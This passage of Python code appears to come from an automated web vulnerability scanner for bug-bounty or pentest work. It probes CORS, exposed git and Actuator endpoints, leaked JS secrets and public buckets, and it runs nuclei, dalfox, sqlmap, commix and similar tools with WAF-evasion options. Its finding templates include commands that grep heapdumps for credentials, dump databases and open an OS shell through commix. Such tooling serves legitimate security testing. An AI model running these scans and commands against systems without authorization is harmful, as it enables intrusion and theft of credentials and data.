                    "(no cookie-authenticated data crosses). Usually not reportable alone.")
        findings.append({"origin": origins_list, "severity": sev, "url": base_url,
            "evidence": f"ACAO reflects foreign origin(s): {origins_list} | ACAC:{creds} | body≈{body_len}B. {note}",
            "command": f'curl -si -H "Origin: https://evil.example.com" "{base_url}" | grep -i access-control',
            "remediation": "Allowlist EXACT known origins; never reflect the Origin header with Allow-Credentials:true."})
    if null_creds:
        findings.append({"origin": "null", "severity": "High", "url": base_url,
            "evidence": "ACAO: null | ACAC: true — exploitable from a sandboxed iframe (origin 'null'). "
                        "Still requires this endpoint to return sensitive/credentialed data.",
            "command": f'curl -si -H "Origin: null" "{base_url}" | grep -i access-control',
            "remediation": "Never allow the 'null' origin with credentials."})
    if wildcard:
        findings.append({"origin": "*", "severity": "Info", "url": base_url,
            "evidence": f"ACAO: * (credentials:{wildcard_creds}). Wildcard is safe for truly PUBLIC data; "
                        "browsers block credentialed wildcard. Report only if it fronts sensitive data.",
            "command": f'curl -si -H "Origin: https://evil.example.com" "{base_url}" | grep -i access-control',
            "remediation": "Scope CORS to specific origins if the resource is not fully public."})
    return findings

def check_exposures(base_url: str) -> list:
    findings = []
    checks = [
        ("/.well-known/jwks.json","Info","JWKS endpoint exposed"),
        ("/.well-known/openid-configuration","Info","OIDC config exposed"),
        ("/main.js.map","Medium","Webpack source map exposed"),
        ("/app.js.map","Medium","Webpack source map exposed"),
        ("/.git/HEAD","Critical","Git HEAD exposed"),
        ("/.git/config","Critical","Git config exposed"),
    ]
    for path, sev, title in checks:
        url = base_url.rstrip("/") + path
        try:
            status, hdrs, body = http_get(url, follow=False, timeout=8)
            h = norm_headers(hdrs); ct = h.get("content-type","")
            if status == 200 and not is_html(ct, body):
                body_text = body[:300].decode("utf-8","replace")
                if path == "/.git/HEAD" and not body_text.startswith("ref:"): continue
                if path == "/.git/config" and "[core]" not in body_text: continue
                if len(body_text.strip()) == 0: continue
                findings.append({"severity":sev,"title":title,"url":url,"content_type":ct,"snippet":body_text.replace("\n"," ").strip()[:150],"command":f'curl -si "{url}"',"remediation":"Block at WAF or remove from webroot"})
        except Exception: pass
    return findings

ACTUATOR_SECRET_KEYS = re.compile(
    r"(pass(word|wd)?|secret|private[_-]?key|api[_-]?key|access[_-]?key|token|"
    r"credential|aws[_-]?secret|datasource\.?url|jdbc|mongodb|connection[_-]?string|"
    r"rds|sa[_-]?password|client[_-]?secret)", re.I)
# jdbc:mysql://user:pass@host / mongodb://user:pass@host etc.
_DB_URI_CREDS = re.compile(r"\b((?:jdbc:)?[a-z]+://)([^:/@\s]+):([^@/\s]+)@", re.I)


def _walk_json(obj, prefix=""):
    """Yield (dotted_key, value) for every scalar in a nested JSON structure."""
    if isinstance(obj, dict):
        for k, v in obj.items():
            yield from _walk_json(v, f"{prefix}.{k}" if prefix else str(k))
    elif isinstance(obj, list):
        for i, v in enumerate(obj):
            yield from _walk_json(v, f"{prefix}[{i}]")
    else:
        yield prefix, obj


def audit_actuator(base_url: str) -> list:
    """Pull Spring Actuator /env, /configprops (+ non-/actuator variants) and extract
    leaked secrets (DB creds, AWS keys, tokens). Reports Critical with MASKED values
    only when a real secret value is present — not merely because the endpoint exists."""
    findings = []
    base = base_url.rstrip("/")
    candidates = ["/actuator/env", "/actuator/configprops", "/env", "/configprops",
                  "/actuator/heapdump"]
    for path in candidates:
        url = base + path
        try:
            st, hdrs, body = http_get(url, follow=False, timeout=10)
        except Exception:
            continue
        if st != 200 or not body:
            continue
        ct = norm_headers(hdrs).get("content-type", "")
        if path.endswith("heapdump"):
            # a reachable heapdump is itself high-impact (contains in-memory secrets)
            if len(body) > 10000 and (b"\x00" in body[:64] or "octet-stream" in ct):
                findings.append({"severity": "High", "category": "actuator",
                    "title": "Spring Actuator heapdump downloadable (in-memory secrets)",
                    "url": url,
                    "evidence": f"{len(body)} bytes of heap returned (HTTP 200). Contains live credentials/tokens.",
                    "command": f'curl -s "{url}" -o heap.bin && strings heap.bin | grep -iE "password|secret|aws|jdbc"',
                    "remediation": "Disable management.endpoint.heapdump / restrict actuator to an internal mgmt port with auth."})
            continue
        if "json" not in ct and not body.lstrip()[:1] in (b"{", b"["):
            continue
        try:
            data = json.loads(body.decode("utf-8", "replace"))
        except Exception:
            continue
        leaks = []
        for key, val in _walk_json(data):
            sval = str(val)
            if not sval or sval in ("******", "null", "True", "False"):
                continue
            # DB/connection URI with inline credentials = always a real leak
            m = _DB_URI_CREDS.search(sval)
            if m:
                leaks.append((key or "datasource", f"{m.group(1)}{m.group(2)}:***MASKED***@…"))
                continue
            # sensitive key name with a substantive, non-masked value
            leaf = key.split(".")[-1]
            if ACTUATOR_SECRET_KEYS.search(leaf) and len(sval) >= 6 and "*" not in sval \
                    and sval.lower() not in ("none", "changeit", "password"):
                masked = sval[:2] + "***" + sval[-2:] if len(sval) > 8 else "***"
                leaks.append((key, masked))
        if leaks:
            sample = "; ".join(f"{k}={v}" for k, v in leaks[:6])
            is_db = any("://" in v for _, v in leaks)
            findings.append({"severity": "Critical", "category": "actuator",
                "title": f"Secrets exposed via Spring Actuator {path}"
                         + (" (DB credentials)" if is_db else ""),
                "url": url,
                "evidence": f"{len(leaks)} sensitive value(s) returned unauthenticated (MASKED): {sample}",
                "command": f'curl -s "{url}" | jq . | grep -iE "pass|secret|jdbc|aws|token|key"',
                "remediation": "Secure Actuator: management.endpoints.web.exposure.exclude=* or require auth + bind to an "
                               "internal port; rotate every exposed credential immediately."})
            break   # one strong finding per host is enough
    return findings


def collect_js_urls(base_url: str) -> tuple:
    js_urls, routes = set(), set()
    try:
        _, _, body = http_get(base_url, timeout=10)
        text = body.decode("utf-8","replace")
        for m in re.finditer(r'src=["\']([^"\']+\.js(?:\?[^"\']*)?)["\']', text):
            src = m.group(1)
            if src.startswith("http"): js_urls.add(src)
            elif src.startswith("//"): js_urls.add("https:"+src)
            elif src.startswith("/"): js_urls.add(f"{urlparse(base_url).scheme}://{urlparse(base_url).netloc}{src}")
        nxt_routes, nxt_chunks = extract_nextjs_routes_and_chunks(base_url, text)
        routes.update(nxt_routes); js_urls.update(nxt_chunks)
    except Exception: pass
    return sorted(list(js_urls))[:60], sorted(list(routes))

def scan_js_secrets(js_url: str) -> tuple:
    secrets, endpoints = [], []
    try:
        status, _, body = http_get(js_url, timeout=10)
        if status != 200: return secrets, endpoints
        text = body.decode("utf-8","replace")
        endpoints = extract_endpoints_from_js(text)
        for name, pattern in JS_SECRET_PATTERNS.items():
            matches = re.findall(pattern, text)
            if not matches: continue

            if name == "Password in URL":
                matches = [m for m in matches if is_valid_secret_url(m)]
                if not matches: continue
                sample = mask_url_password(matches[0])
            else:
                sample = _longest_token(matches[0])[:60]

            # JWT: emit only the structured crypto findings — no duplicate generic row.
            if name == "JWT Token":
                for token_match in matches[:3]:
                    for jf in audit_jwt_token(_longest_token(token_match), js_url):
                        secrets.append({
                            "severity":jf["severity"],"type":jf.get("type","jwt"),
                            "url":js_url,"detail":jf.get("title","JWT issue"),
                            "sample":_longest_token(token_match)[:40]+"...","command":jf.get("command",""),
                            "remediation":jf.get("remediation","Rotate token")
                        })
                continue

            # Entropy gate for FP-prone patterns: a low-randomness match (e.g. a
            # repeated placeholder in minified JS) is dropped rather than reported.
            if name in ENTROPY_GATED:
                token = _longest_token(matches[0])
                core = re.sub(r'^(sk-|AIza|Bearer\s+)', '', token, flags=re.I)
                if shannon_entropy(core) < 3.2:
                    continue

            sev = SECRET_SEVERITY.get(name, "Medium")
            secrets.append({"severity":sev,
                "type":name,"url":js_url,"detail":f"{len(matches)} match(es) of '{name}'","sample":sample,
                "command":f'curl -s "{js_url}" | grep -aEo "{pattern[:40]}"',
                "remediation":"Verify the key is live, then rotate it and remove from client-side code"})
    except Exception: pass
    return secrets, endpoints

def check_s3_buckets(domain: str) -> list:
    findings = []
    base = domain.split(".")[0]
    parts = [base, domain.replace(".","-"), domain.replace(".","")]
    prefixes = ["","dev-","staging-","prod-","backup-","data-","assets-","media-","static-","files-","uploads-","logs-"]
    buckets = set()
    for p in parts:
        for pref in prefixes:
            buckets.add(f"{pref}{p}")
            if pref: buckets.add(f"{p}-{pref.rstrip('-')}")
    for bucket in list(buckets)[:25]:
        for endpoint in [
            f"https://{bucket}.s3.amazonaws.com",
            f"https://storage.googleapis.com/{bucket}",
        ]:
            try:
                status, _, body = http_get(endpoint, timeout=5)
                snippet = body[:200].decode("utf-8","replace")
                if status == 200:
                    findings.append({"severity":"Critical","bucket":bucket,"detail":f"Cloud storage publicly readable: {bucket}","snippet":snippet[:100],"command":f'curl -si "{endpoint}"',"remediation":"Set bucket ACL to private"})
                elif status == 403:
                    findings.append({"severity":"Info","bucket":bucket,"detail":f"Bucket exists but private: {bucket}","command":f'curl -si "{endpoint}"'})
            except Exception: pass
    return findings

def run_nuclei(target: str, out_dir: Path, include_cve: bool = True,
               update_templates: bool = False) -> list:
    findings = []
    nuclei_path = subprocess.run(["which","nuclei"], capture_output=True, text=True).stdout.strip()
    if not nuclei_path:
        return [{"error":"nuclei not found — install: go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest"}]
    # Grab the newest CVE/exposure templates first ("check all CVE + new ones").
    if update_templates:
        try:
            subprocess.run([nuclei_path, "-update-templates"], timeout=180, capture_output=True)
        except Exception:
            pass
    out_file = out_dir / "nuclei_output.jsonl"
    # OAST (interactsh) left ENABLED — it powers nuclei's blind SSRF/RCE/OOB
    # templates, which are among its highest-value checks. The old code passed
    # -no-interactsh, silently disabling all of them.
    # 'cve' tag added so nuclei's full CVE template set runs (the canonical
    # "check with all CVEs" engine) alongside the config/exposure checks.
    tags = "misconfig,exposure,config,headers,ssl,file,token,generic"
    if include_cve:
        tags += ",cve,osint,default-login,takeover,intrusive"
    cmd = [nuclei_path, "-u", target,"-tags",tags,
           "-severity","critical,high,medium,low,info","-jsonl","-o",str(out_file),"-silent",
           "-rl",str(int(HTTP_CFG["rate"]) or 50),"-c",str(HTTP_CFG["threads"])]
    try:
        subprocess.run(cmd, timeout=600, capture_output=True)
        if out_file.exists():
            for line in out_file.read_text().splitlines():
                try:
                    n = json.loads(line)
                    findings.append({"severity":n.get("info",{}).get("severity","info").capitalize(),
                        "category":"nuclei","title":n.get("info",{}).get("name","nuclei finding"),
                        "url":n.get("matched-at",target),"detail":n.get("info",{}).get("description",""),
                        "command":f"nuclei -u {target} -id {n.get('template-id','')}",
                        "remediation":n.get("info",{}).get("remediation","")})
                except Exception: pass
    except subprocess.TimeoutExpired:
        findings.append({"error":"nuclei timed out (600s) — narrow scope or lower -rl"})
    except Exception as e:
        findings.append({"error":str(e)})
    return findings

# ── CVE-feed auto-confirmation via nuclei (v5.9.1) ───────────────────────────
# The NVD keyword feed produces LEADS (tech-name matches), which were previously
# dumped as unverified noise. Instead, actually TEST each lead: run nuclei with
# that CVE's own template against the live target and keep ONLY the CVEs whose
# template fires. A lead that "does nothing" is dropped, never shown as a finding.
_CVE_NUCLEI_HITS: set = set()      # CVE ids nuclei confirmed present this run
_CVE_NUCLEI_RAN: bool = False      # did the confirm pass actually execute?

def confirm_cves_with_nuclei(target: str, cve_ids: list) -> set:
    """Run nuclei with the given CVE template-ids against `target`; return the
    set of CVE ids whose template actually MATCHED (confirmed present on target).
    Empty set = none fired (or no template exists) → those leads are dropped."""
    hits: set = set()
    ids = [c.upper() for c in dict.fromkeys(cve_ids)
           if re.match(r"(?i)^CVE-\d{4}-\d+$", c or "")]
    if not ids:
        return hits
    nuclei_path = subprocess.run(["which", "nuclei"], capture_output=True, text=True).stdout.strip()
    if not nuclei_path:
        return hits
    fd, out_path = tempfile.mkstemp(suffix=".jsonl", prefix="nuclei_cve_confirm_")
    os.close(fd)
    out_file = Path(out_path)
    cmd = [nuclei_path, "-u", target, "-id", ",".join(ids),
           "-jsonl", "-o", str(out_file), "-silent",
           "-rl", str(int(HTTP_CFG["rate"]) or 50), "-c", str(HTTP_CFG["threads"])]
    try:
        subprocess.run(cmd, timeout=600, capture_output=True)
        if out_file.exists():
            for line in out_file.read_text().splitlines():
                try:
                    tid = json.loads(line).get("template-id", "") or ""
                except Exception:
                    continue
                m = re.search(r"(?i)CVE-\d{4}-\d+", tid)
                if m:
                    hits.add(m.group(0).upper())
    except Exception:
        pass
    finally:
        try:
            out_file.unlink()
        except OSError:
            pass
    return hits

def parse_dalfox_output(text: str, min_confidence: float = 0.8) -> list:
    findings = []
    block_re = re.compile(r'\((\d+)\)\s+(\S+)\s+\[(\w+)\]\s*\n.*?url\s*:\s*(\S+)\s*\n.*?context\s*:\s*(\S+)\s*\n.*?payload\s*:\s*(.+?)\s*\n.*?confidence\s*:\s*([\d.]+)', re.DOTALL)
    by_param: dict = {}
    for m in block_re.finditer(text):
        idx, param, method, url, ctx, payload, conf_str = m.groups()
        try: conf = float(conf_str)
        except (ValueError, TypeError): conf = 0.0
        if conf < min_confidence: continue
        key = param.lower()
        if key not in by_param:
            by_param[key] = {"param":param,"method":method,"url":url,"context":ctx,"confidence":conf,"payloads":[],"poc_urls":[]}
        by_param[key]["payloads"].append(payload.strip())
        by_param[key]["confidence"] = max(by_param[key]["confidence"], conf)
    for key, info in by_param.items():
        conf = info["confidence"]
        sev = "High" if conf >= 1.4 else ("Medium" if conf >= 1.0 else "Low")
        findings.append({"severity":sev,"category":"xss-dalfox","title":f"DOM XSS — param '{info['param']}' [{info['method']}] (conf {conf:.2f})",
            "url":info["url"].split("?")[0],"evidence":f"Parameter: {info['param']} | Payloads: {len(info['payloads'])} | Sample: {info['payloads'][0][:120]}",
            "command":f"# PoC: {info['poc_urls'][0] if info['poc_urls'] else info['url']}",
            "remediation":"Sanitise param values before DOM insertion; use textContent; enforce strict CSP"})
    return findings

# ══════════════════════════════════════════════════════════════════════════════
#  EXTERNAL SCANNER ORCHESTRATION — actually RUN the best-in-class tools at full
#  capability (not a Python re-implementation), parse their output into findings.
#  dalfox (WAF-evasion + DOM mining + blind), sqlmap, ghauri. Each runs only if
#  installed; otherwise the native detectors still cover the basics.
# ══════════════════════════════════════════════════════════════════════════════
def run_dalfox(urls: list, oob: str = "", active: bool = False, min_conf: float = 0.0) -> list:
    """Run dalfox at FULL capability over the discovered parameter surface:
    DOM mining (--mining-dom), deep DOM XSS (--deep-domxss), WAF evasion
    (--waf-evasion), and blind XSS to our OAST (-b) when a listener is up.
    Parses dalfox's JSON PoCs into findings (verified PoCs → confirmed)."""
    exe = shutil.which("dalfox")
    urls = [u for u in dict.fromkeys(urls or []) if u.startswith("http")][:30]
    if not exe or not urls:
        return []
    fd, outp = tempfile.mkstemp(suffix=".json", prefix="dalfox_"); os.close(fd)
    cmd = [exe, "pipe", "--format", "json", "--silence", "--no-color", "--no-spinner",
           "--mining-dom", "--deep-domxss", "--waf-evasion", "--worker", "40",
           "--timeout", "10", "-o", outp]
    if oob:
        cmd += ["-b", oob]
    try:
        subprocess.run(cmd, input=("\n".join(urls)).encode(),
                       capture_output=True, timeout=1200)
    except Exception:
        try: os.remove(outp)
        except Exception: pass
        return []
    data = ""
    try:
        data = open(outp, "r", errors="replace").read()
    except Exception:
        pass
    finally:
        try: os.remove(outp)
        except Exception: pass
    try:
        arr = json.loads(data) if data.strip() else []
    except Exception:
        return parse_dalfox_output(data, 0.0)   # fallback to the legacy text parser
    findings, seen = [], set()
    for o in (arr if isinstance(arr, list) else []):
        if not isinstance(o, dict):
            continue
        param = o.get("param") or o.get("inject_type") or "?"
        poc = o.get("data") or o.get("poc") or ""
        itype = o.get("inject_type") or o.get("type") or "XSS"
        vtype = (o.get("type") or "").upper()          # V=verified, R=reflected, G=grep
        sev = (o.get("severity") or ("High" if vtype == "V" else "Medium")).title()
        if sev not in ("Critical", "High", "Medium", "Low", "Info"):
            sev = "Medium"
        key = (param, poc[:90])
        if key in seen:
            continue
        seen.add(key)
        verdict = "yes" if vtype == "V" else "manual"
        findings.append({
            "severity": sev, "category": "xss-dalfox",
            "title": f"XSS (dalfox{'·verified' if vtype=='V' else ''}) — param '{param}' [{itype}]",
            "url": (poc.split("?")[0] if poc else urls[0]),
            "evidence": f"dalfox PoC: {poc[:220]}" + (f" | {o.get('cwe')}" if o.get("cwe") else ""),
            "exploit": {"verdict": verdict,
                "impact": "Reflected/DOM XSS triggered by dalfox." if vtype == "V"
                          else "Reflection/sink reported by dalfox — confirm in a browser.",
                "steps": [f"curl -s '{poc}'" if poc else f"dalfox url '{urls[0]}' --deep-domxss"]},
            "command": f"dalfox url '{urls[0]}' --mining-dom --deep-domxss --waf-evasion"
                       + (f" -b {oob}" if oob else ""),
            "remediation": "Context-aware output encoding; strict CSP; avoid dangerous DOM sinks (innerHTML/eval)."})
    return findings


def run_sqlmap(urls: list, active: bool = False, base_url: str = "") -> list:
    """Run sqlmap at FULL depth on the discovered surface (active only — intrusive).
    --level 5 --risk 3 covers every injection point (incl. cookies/headers) and the
    high-risk payloads; tamper scripts beat common WAFs; --forms + --crawl let it
    find and test POST forms even when no ?param URL was discovered (the common case
    on SPA/auth-walled targets). Reports a CONFIRMED sqli when sqlmap says a
    parameter is injectable."""
    exe = shutil.which("sqlmap")
    if not exe or not active:
        return []
    param_urls = [u for u in dict.fromkeys(urls or []) if u.startswith("http") and "?" in u][:8]
    findings, seen = [], set()
    _TAMPER = "space2comment,between,randomcase,charencode"

    def _parse(out: str, target: str):
        if re.search(r"is vulnerable|following injection point|back-end DBMS|identified the following injection", out, re.I):
            params = list(dict.fromkeys(re.findall(r"Parameter:\s*([^\s(]+)", out)))
            dbms_m = re.search(r"back-end DBMS:\s*(.+)", out)
            dbms = dbms_m.group(1).strip()[:60] if dbms_m else ""
            key = (target, tuple(params))
            if key in seen:
                return
            seen.add(key)
            findings.append({
                "severity": "Critical", "category": "sqli",
                "title": f"SQL injection confirmed by sqlmap{(' — ' + params[0]) if params else ''}",
                "url": target,
                "evidence": f"sqlmap confirmed an injection point{f'; DBMS: {dbms}' if dbms else ''}"
                            f"{'; params: ' + ', '.join(params) if params else ''}.",
                "exploit": {"verdict": "yes", "impact": "Database injection confirmed by sqlmap.",
                    "steps": [f"sqlmap -u '{target}' --batch --dbs   # then --dump the in-scope data only"]},
                "command": f"sqlmap -u '{target}' --batch --level 5 --risk 3 --random-agent --tamper={_TAMPER}",
                "remediation": "Use parameterised queries / prepared statements; least-privilege DB account."})

    # 1. Every discovered parameterised URL, deep.
    for u in param_urls:
        cmd = [exe, "-u", u, "--batch", "--level", "5", "--risk", "3", "--random-agent",
               "--smart", "--tamper", _TAMPER, "--timeout", "15", "--retries", "1",
               "--disable-coloring", "-v", "0"]
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=1200)
        except Exception:
            continue
        _parse((r.stdout or "") + (r.stderr or ""), u)

    # 2. No ?param URL found (SPA / auth-walled) — let sqlmap crawl + test forms
    #    from the base URL so POST-body and form params still get covered.
    if not param_urls and base_url:
        cmd = [exe, "-u", base_url, "--batch", "--crawl", "2", "--forms",
               "--level", "5", "--risk", "3", "--random-agent", "--smart",
               "--tamper", _TAMPER, "--timeout", "15", "--retries", "1",
               "--disable-coloring", "-v", "0"]
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=1200)
            _parse((r.stdout or "") + (r.stderr or ""), base_url + " (crawl+forms)")
        except Exception:
            pass
    return findings


def run_ghauri(urls: list, active: bool = False) -> list:
    """Run ghauri (fast SQLi) on parameterised URLs (active only)."""
    exe = shutil.which("ghauri")
    urls = [u for u in dict.fromkeys(urls or []) if u.startswith("http") and "?" in u][:8]
    if not exe or not active or not urls:
        return []
    findings = []
    for u in urls:
        try:
            r = subprocess.run([exe, "-u", u, "--batch", "--level", "2"],
                               capture_output=True, text=True, timeout=600)
        except Exception:
            continue
        out = (r.stdout or "") + (r.stderr or "")
        if re.search(r"is vulnerable|injectable|parameter .* is vulnerable", out, re.I):
            findings.append({
                "severity": "Critical", "category": "sqli",
                "title": "SQL injection confirmed by ghauri",
                "url": u,
                "evidence": "ghauri reported the parameter injectable.",
                "exploit": {"verdict": "yes", "impact": "Database injection confirmed by ghauri.",
                    "steps": [f"ghauri -u '{u}' --batch --dbs"]},
                "command": f"ghauri -u '{u}' --batch --level 2",
                "remediation": "Use parameterised queries / prepared statements."})
    return findings


def enrich_urls_with_tools(domain: str, base_url: str, cap: int = 3000) -> tuple:
    """Pull URLs from EVERY installed discovery tool so the injection/dalfox/nuclei
    surface is as wide as a full manual recon chain would find. Passive sources
    (gau, waybackurls) + deep crawlers (katana w/ JS parsing + known-files + form
    extraction, gospider, hakrawler) + paramspider. De-duplicated with `uro` when
    present. Returns (urls, ran)."""
    urls, ran = set(), []
    def _run(cmd, stdin=None, timeout=180):
        try:
            r = subprocess.run(cmd, input=stdin, capture_output=True, text=True, timeout=timeout)
            return (r.stdout or "")
        except Exception:
            return ""
    if shutil.which("gau"):
        ran.append("gau")
        for ln in _run(["gau", "--threads", "5", "--subs", domain]).splitlines():
            if ln.startswith("http"): urls.add(ln.strip())
    if shutil.which("waybackurls"):
        ran.append("waybackurls")
        for ln in _run(["waybackurls", domain], timeout=120).splitlines():
            if ln.startswith("http"): urls.add(ln.strip())
    if shutil.which("katana"):
        ran.append("katana")
        # Deep crawl at FULL capability: JS crawling (-jc) + JS-file endpoint
        # parsing (-jsl), known-files (robots/sitemap) (-kf all), automatic form
        # filling (-aff) so POST/GET params surface, depth 3. These are the flags
        # the stand-alone katana recon one-liner uses; the old -d 2 missed most of it.
        kcmd = ["katana", "-u", base_url, "-jc", "-jsl", "-kf", "all", "-aff",
                "-silent", "-d", "3", "-timeout", "10", "-c", str(HTTP_CFG.get("threads", 15))]
        for ln in _run(kcmd, timeout=360).splitlines():
            if ln.startswith("http"): urls.add(ln.strip())
    if shutil.which("gospider"):
        ran.append("gospider")
        # -q quiet, print URLs only; strip gospider's "[type] - URL" prefix
        for ln in _run(["gospider", "-s", base_url, "-d", "3", "-c", "10",
                        "--js", "--sitemap", "--robots", "-q", "-t", "10"],
                       timeout=300).splitlines():
            m = re.search(r"(https?://\S+)", ln)
            if m: urls.add(m.group(1).strip())
    if shutil.which("hakrawler"):
        ran.append("hakrawler")
        for ln in _run(["hakrawler", "-d", "3", "-subs", "-u"],
                       stdin=base_url + "\n", timeout=240).splitlines():
            if ln.startswith("http"): urls.add(ln.strip())
    if shutil.which("paramspider"):
        ran.append("paramspider")
        # paramspider writes to results/<domain>.txt; read whatever it produced
        _run(["paramspider", "-d", domain, "--subs", "-q"], timeout=180)
        for cand in (Path("results") / f"{domain}.txt", Path(f"{domain}.txt")):
            try:
                if cand.exists():
                    for ln in cand.read_text(errors="replace").splitlines():
                        if ln.startswith("http"): urls.add(ln.strip())
            except Exception:
                pass
    # Collapse near-duplicate URLs (same path, same param set) with uro when present
    if shutil.which("uro") and urls:
        deduped = _run(["uro"], stdin="\n".join(urls), timeout=120)
        if deduped.strip():
            urls = {ln.strip() for ln in deduped.splitlines() if ln.startswith("http")}
    # keep the parameterised ones first (they're what injection needs)
    out = [u for u in urls if "?" in u and "=" in u.split("?", 1)[1]]
    out += [u for u in urls if u not in out]
    return out[:cap], ran


def run_arjun(endpoints: list, methods: str = "GET,POST") -> list:
    """Active parameter discovery with arjun: brute-force HIDDEN parameter names
    on each endpoint. Critical on SPA / auth-walled targets where gau/wayback find
    nothing to inject into — arjun manufactures the parameter surface. Returns a
    list of parameterised URLs (endpoint?found=param...) ready for injection."""
    exe = shutil.which("arjun")
    endpoints = [u.split("?")[0] for u in dict.fromkeys(endpoints or []) if u.startswith("http")][:20]
    if not exe or not endpoints:
        return []
    out_urls = []
    for ep in endpoints:
        fd, outp = tempfile.mkstemp(suffix=".json", prefix="arjun_"); os.close(fd)
        try:
            subprocess.run([exe, "-u", ep, "-m", methods, "-oJ", outp, "-q",
                            "--stable", "-t", "10"],
                           capture_output=True, timeout=300)
            data = json.loads(open(outp, errors="replace").read() or "{}")
        except Exception:
            data = {}
        finally:
            try: os.remove(outp)
            except Exception: pass
        # arjun JSON: {endpoint: {"params": [...], "method": "GET"}} (shape varies)
        for key, info in (data.items() if isinstance(data, dict) else []):
            params = info.get("params", []) if isinstance(info, dict) else []
            if params:
                qs = "&".join(f"{p}=1" for p in params[:12])
                sep = "&" if "?" in key else "?"
                out_urls.append(f"{key}{sep}{qs}")
    return list(dict.fromkeys(out_urls))


def run_nuclei_dast(urls: list, base_url: str = "", oob: str = "",
                    out_dir: Path = None) -> list:
    """Run nuclei's DAST / fuzzing engine (-dast) over the discovered URL surface.
    This is nuclei's active injection engine: it fuzzes parameters for SQLi, XSS,
    SSTI, command injection, SSRF, open-redirect, CRLF, LFI and more using the
    fuzzing template set. The old code never enabled it (biggest missed capability).
    Feeds the whole parameterised URL list via -l, plus the base URL."""
    exe = shutil.which("nuclei")
    if not exe:
        return []
    targets = [u for u in dict.fromkeys(urls or []) if u.startswith("http")]
    # prioritise parameterised URLs; fall back to base_url so it still fuzzes paths
    param_targets = [u for u in targets if "?" in u and "=" in u.split("?", 1)[1]]
    feed = (param_targets or targets or ([base_url] if base_url else []))[:800]
    if not feed:
        return []
    out_dir = out_dir or Path(tempfile.gettempdir())
    fd_in, list_path = tempfile.mkstemp(suffix=".txt", prefix="nuclei_dast_in_"); os.close(fd_in)
    Path(list_path).write_text("\n".join(feed))
    fd_out, out_path = tempfile.mkstemp(suffix=".jsonl", prefix="nuclei_dast_"); os.close(fd_out)
    # nuclei runs its OWN interactsh by default, so blind payloads self-confirm;
    # no -iserver needed (that flag wants a full server URL, not an OAST subdomain).
    cmd = [exe, "-l", list_path, "-dast", "-jsonl", "-o", out_path, "-silent",
           "-rl", str(int(HTTP_CFG["rate"]) or 50), "-c", str(HTTP_CFG["threads"]),
           "-timeout", "10"]
    findings = []
    try:
        subprocess.run(cmd, timeout=1800, capture_output=True)
        for line in Path(out_path).read_text(errors="replace").splitlines():
            try:
                n = json.loads(line)
            except Exception:
                continue
            info = n.get("info", {})
            findings.append({
                "severity": (info.get("severity", "medium") or "medium").capitalize(),
                "category": "nuclei-dast",
                "title": f"DAST: {info.get('name', 'fuzzing match')}",
                "url": n.get("matched-at", n.get("host", base_url)),
                "evidence": (n.get("extracted-results") and
                             f"extracted: {n.get('extracted-results')}") or
                            info.get("description", "nuclei fuzzing template matched"),
                "exploit": {"verdict": "yes",
                    "impact": info.get("description", "Active fuzzing payload matched."),
                    "steps": [f"nuclei -u '{n.get('matched-at','')}' -id {n.get('template-id','')} -dast"]},
                "command": f"nuclei -l urls.txt -dast -id {n.get('template-id','')}",
                "remediation": info.get("remediation", "Validate/encode parameter input; use allow-lists.")})
    except Exception:
        pass
    finally:
        for p in (list_path, out_path):
            try: os.remove(p)
            except Exception: pass
    return findings


def run_commix(urls: list, active: bool = False) -> list:
    """Command-injection confirmation with commix (active only). Reports CONFIRMED
    cmdi when commix identifies an injectable parameter."""
    exe = shutil.which("commix")
    urls = [u for u in dict.fromkeys(urls or []) if u.startswith("http") and "?" in u][:6]
    if not exe or not active or not urls:
        return []
    findings = []
    for u in urls:
        try:
            r = subprocess.run([exe, "-u", u, "--batch", "--level", "2",
                                "--skip-waf", "--timeout", "15"],
                               capture_output=True, text=True, timeout=600)
        except Exception:
            continue
        out = (r.stdout or "") + (r.stderr or "")
        if re.search(r"is vulnerable|injection point|appears to be injectable", out, re.I):
            findings.append({
                "severity": "Critical", "category": "cmdi",
                "title": "OS command injection confirmed by commix",
                "url": u,
                "evidence": "commix reported the parameter injectable (OS command execution).",
                "exploit": {"verdict": "yes", "impact": "Remote command execution via parameter.",
                    "steps": [f"commix -u '{u}' --batch --os-shell   # in-scope PoC only"]},
                "command": f"commix -u '{u}' --batch --level 2",
                "remediation": "Never pass user input to a shell; use parameterised exec/allow-lists."})
    return findings


def run_crlfuzz(urls: list, active: bool = False) -> list:
    """CRLF / HTTP-header injection with crlfuzz over the URL surface."""
    exe = shutil.which("crlfuzz")
    targets = [u for u in dict.fromkeys(urls or []) if u.startswith("http")][:400]
    if not exe or not targets:
        return []
    findings = []
    try:
        r = subprocess.run([exe, "-s", "-c", str(HTTP_CFG.get("threads", 15))],
                           input="\n".join(targets), capture_output=True, text=True, timeout=600)
    except Exception:
        return []
    for ln in (r.stdout or "").splitlines():
        m = re.search(r"(https?://\S+)", ln)
        if m:
            u = m.group(1)
            findings.append({
                "severity": "Medium", "category": "crlf",
                "title": "CRLF / HTTP response-header injection",
                "url": u,
                "evidence": "crlfuzz injected a CR/LF sequence that reflected into the response headers.",
                "exploit": {"verdict": "yes", "impact": "Header injection → cache poisoning / session fixation / XSS.",
                    "steps": [f"crlfuzz -u '{u}' -v"]},
                "command": f"crlfuzz -u '{u}'",
                "remediation": "Strip CR/LF from values placed in response headers; use the framework's header API."})
    return findings


def run_kxss(urls: list) -> list:
    """kxss: which parameters reflect XSS metacharacters unfiltered (fast lead,
    passive — pairs with dalfox for confirmation)."""
    exe = shutil.which("kxss")
    targets = [u for u in dict.fromkeys(urls or []) if u.startswith("http") and "?" in u][:500]
    if not exe or not targets:
        return []
    findings = []
    try:
        r = subprocess.run([exe], input="\n".join(targets),
                           capture_output=True, text=True, timeout=300)
    except Exception:
        return []
    for ln in (r.stdout or "").splitlines():
        m = re.search(r"param:\s*(\S+).*?on\s+(https?://\S+)", ln, re.I) or \
            re.search(r"(https?://\S+)", ln)
        if not m:
            continue
        if m.lastindex == 2:
            param, u = m.group(1), m.group(2)
        else:
            param, u = "?", m.group(1)
        chars_m = re.search(r"unfiltered:\s*(.+)$", ln)
        chars = chars_m.group(1).strip() if chars_m else "< > \" ' ( )"
        findings.append({
            "severity": "Low", "category": "xss-lead",
            "title": f"Reflected XSS lead — param '{param}' reflects metacharacters unfiltered",
            "url": u,
            "evidence": f"kxss: param '{param}' reflects {chars} unescaped.",
